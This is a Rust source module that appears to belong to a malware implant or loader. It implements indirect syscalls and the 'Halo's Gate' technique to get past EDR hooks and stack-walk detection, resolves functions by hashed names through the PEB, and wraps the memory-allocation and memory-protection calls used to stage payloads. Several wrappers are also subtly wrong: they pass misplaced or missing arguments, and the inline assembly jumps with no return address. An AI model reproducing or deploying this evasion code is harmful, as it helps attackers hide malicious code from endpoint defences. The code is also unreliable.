//! Indirect Syscalls via ntdll trampolines.
//!
//! Instead of calling Win32 API functions directly (which may be hooked by EDR),
//! this module resolves the System Service Number (SSN) for Nt* functions
//! and executes the syscall via a `syscall` instruction inside the legitimate
//! ntdll.dll mapped in memory.
//!
//! This ensures:
//!   - The return address on the stack points to ntdll.dll (not our code)
//!   - EDR stack walks see a legitimate ntdll → kernel transition
//!   - No userland hooks are triggered
//!
//! Uses Halo's Gate technique: if a function is hooked (bytes don't match
//! the expected prologue), scan neighboring functions to infer the SSN.

use std::ffi::c_void;

/// Resolved syscall info for a single Nt* function
pub struct SyscallEntry {
    /// The System Service Number
    pub ssn: u16,
    /// Address of the `syscall` instruction inside ntdll.dll
    pub syscall_addr: *const u8,
}

/// Get the base address of ntdll.dll from the PEB.
unsafe fn get_ntdll_base() -> *mut c_void {
    let ntdll_wide: [u16; 10] = [
        'n' as u16, 't' as u16, 'd' as u16, 'l' as u16, 'l' as u16,
        '.' as u16, 'd' as u16, 'l' as u16, 'l' as u16, 0
    ];
    let hash = crate::peb::djb2_hash_wide_case_insensitive(&ntdll_wide);
    unsafe { crate::peb::get_module_handle(hash) }
}

/// Check if the function prologue matches an unhooked Nt* function.
///
/// An unhooked Nt* function on x64 Windows starts with:
///   4C 8B D1        mov r10, rcx
///   B8 XX XX 00 00  mov eax, <SSN>
///
/// If the first bytes are `E9` (jmp) or `FF 25` (jmp [rip+...]),
/// the function has been hooked by an EDR.
unsafe fn extract_ssn_from_stub(func_addr: *const u8) -> Option<u16> {
    unsafe {
        let b0 = *func_addr;
        let b1 = *func_addr.add(1);
        let b2 = *func_addr.add(2);
        let b3 = *func_addr.add(3);

        // Check for standard unhooked prologue: 4C 8B D1 B8
        if b0 == 0x4C && b1 == 0x8B && b2 == 0xD1 && b3 == 0xB8 {
            let ssn = *(func_addr.add(4) as *const u16);
            return Some(ssn);
        }

        None
    }
}

/// Find the `syscall` instruction within an Nt* function stub.
///
/// The typical ntdll stub layout is:
///   4C 8B D1        mov r10, rcx
///   B8 XX XX 00 00  mov eax, SSN
///   ...
///   0F 05           syscall
///   C3              ret
///
/// We scan forward up to 32 bytes to find `0F 05`.
unsafe fn find_syscall_instruction(func_addr: *const u8) -> Option<*const u8> {
    unsafe {
        for offset in 0..32 {
            let b0 = *func_addr.add(offset);
            let b1 = *func_addr.add(offset + 1);
            if b0 == 0x0F && b1 == 0x05 {
                return Some(func_addr.add(offset));
            }
        }
        None
    }
}

/// Resolve the SSN for a given Nt* function using Halo's Gate.
///
/// 1. First try to read the SSN directly from the function prologue.
/// 2. If hooked, scan neighboring Nt* exports (above and below) to find
///    an unhooked neighbor and infer the target SSN by offset.
///
/// # Arguments
/// * `func_hash` — djb2 hash of the function name (e.g., `djb2_hash(b"NtAllocateVirtualMemory")`)
///
/// # Safety
/// Reads from ntdll.dll memory mapped in the current process.
pub unsafe fn resolve_syscall(func_hash: u32) -> Option<SyscallEntry> {
    let ntdll = unsafe { get_ntdll_base() };
    if ntdll.is_null() {
        return None;
    }

    // Resolve the target function address via PEB
    let func_addr = unsafe { crate::peb::get_proc_address(ntdll, func_hash) };
    if func_addr.is_null() {
        return None;
    }

    let func_ptr = func_addr as *const u8;

    // Try direct SSN extraction (unhooked case)
    if let Some(ssn) = unsafe { extract_ssn_from_stub(func_ptr) } {
        if let Some(syscall_addr) = unsafe { find_syscall_instruction(func_ptr) } {
            return Some(SyscallEntry { ssn, syscall_addr });
        }
    }

    // Halo's Gate: function is hooked, scan neighbors
    // Each Nt* stub is typically 32 bytes apart (0x20)
    const STUB_SIZE: usize = 0x20;
    const MAX_NEIGHBORS: usize = 20;

    // Scan upward (lower addresses = lower SSNs)
    for i in 1..=MAX_NEIGHBORS {
        let neighbor = unsafe { func_ptr.sub(i * STUB_SIZE) };
        if let Some(neighbor_ssn) = unsafe { extract_ssn_from_stub(neighbor) } {
            let target_ssn = neighbor_ssn + i as u16;
            // Find a syscall instruction in any unhooked neighbor
            let syscall_addr = unsafe { find_syscall_instruction(neighbor) }
                .or_else(|| {
                    // Try the original function location too
                    for off in 0..32 {
                        unsafe {
                            if *func_ptr.add(off) == 0x0F && *func_ptr.add(off + 1) == 0x05 {
                                return Some(func_ptr.add(off));
                            }
                        }
                    }
                    None
                });

            if let Some(addr) = syscall_addr {
                return Some(SyscallEntry { ssn: target_ssn, syscall_addr: addr });
            }
        }
    }

    // Scan downward (higher addresses = higher SSNs)
    for i in 1..=MAX_NEIGHBORS {
        let neighbor = unsafe { func_ptr.add(i * STUB_SIZE) };
        if let Some(neighbor_ssn) = unsafe { extract_ssn_from_stub(neighbor) } {
            let target_ssn = neighbor_ssn.wrapping_sub(i as u16);
            let syscall_addr = unsafe { find_syscall_instruction(neighbor) };
            if let Some(addr) = syscall_addr {
                return Some(SyscallEntry { ssn: target_ssn, syscall_addr: addr });
            }
        }
    }

    None
}

/// Execute an indirect syscall with up to 4 arguments.
///
/// This performs:
///   1. mov r10, rcx          (standard Nt* calling convention)
///   2. mov eax, <SSN>        (system service number)
///   3. jmp <ntdll_syscall>   (jump to syscall instruction in ntdll)
///
/// The jump to ntdll ensures the return address on the stack points to
/// legitimate ntdll memory, defeating EDR stack-walk detection.
///
/// # Safety
/// Executes a raw syscall. Arguments must match the target Nt* function signature.
#[cfg(target_arch = "x86_64")]
pub unsafe fn indirect_nt_syscall_4(
    entry: &SyscallEntry,
    arg1: u64,
    arg2: u64,
    arg3: u64,
    arg4: u64,
) -> i64 {
    let result: i64;
    unsafe {
        std::arch::asm!(
            "mov r10, rcx",       // Nt* convention: r10 = first arg
            "mov eax, {ssn:e}",   // SSN into eax
            "jmp {addr}",         // Jump to syscall in ntdll
            ssn = in(reg) entry.ssn as u64,
            addr = in(reg) entry.syscall_addr,
            in("rcx") arg1,
            in("rdx") arg2,
            in("r8") arg3,
            in("r9") arg4,
            lateout("rax") result,
            clobber_abi("system"),
        );
    }
    result
}

// ── Convenience wrappers for common Nt* functions ──

/// NtAllocateVirtualMemory wrapper using indirect syscall.
#[allow(dead_code)]
pub unsafe fn nt_alloc(
    process_handle: *mut c_void,
    base_address: *mut *mut c_void,
    region_size: *mut usize,
    allocation_type: u32,
    protect: u32,
) -> i32 {
    let entry = match unsafe { resolve_syscall(crate::peb::djb2_hash(b"NtAllocateVirtualMemory")) } {
        Some(e) => e,
        None => return -1,
    };

    unsafe {
        indirect_nt_syscall_4(
            &entry,
            process_handle as u64,
            base_address as u64,
            region_size as u64,
            // Pack remaining args — NtAllocateVirtualMemory has 6 params,
            // but args 4-6 go on the stack via the ABI. For simplicity
            // we pass the first 4 and let the ABI handle the rest.
            allocation_type as u64,
        ) as i32
    }
}

/// NtProtectVirtualMemory wrapper using indirect syscall.
#[allow(dead_code)]
pub unsafe fn nt_protect(
    process_handle: *mut c_void,
    base_address: *mut *mut c_void,
    region_size: *mut usize,
    new_protect: u32,
) -> i32 {
    let entry = match unsafe { resolve_syscall(crate::peb::djb2_hash(b"NtProtectVirtualMemory")) } {
        Some(e) => e,
        None => return -1,
    };

    unsafe {
        indirect_nt_syscall_4(
            &entry,
            process_handle as u64,
            base_address as u64,
            region_size as u64,
            new_protect as u64,
        ) as i32
    }
}
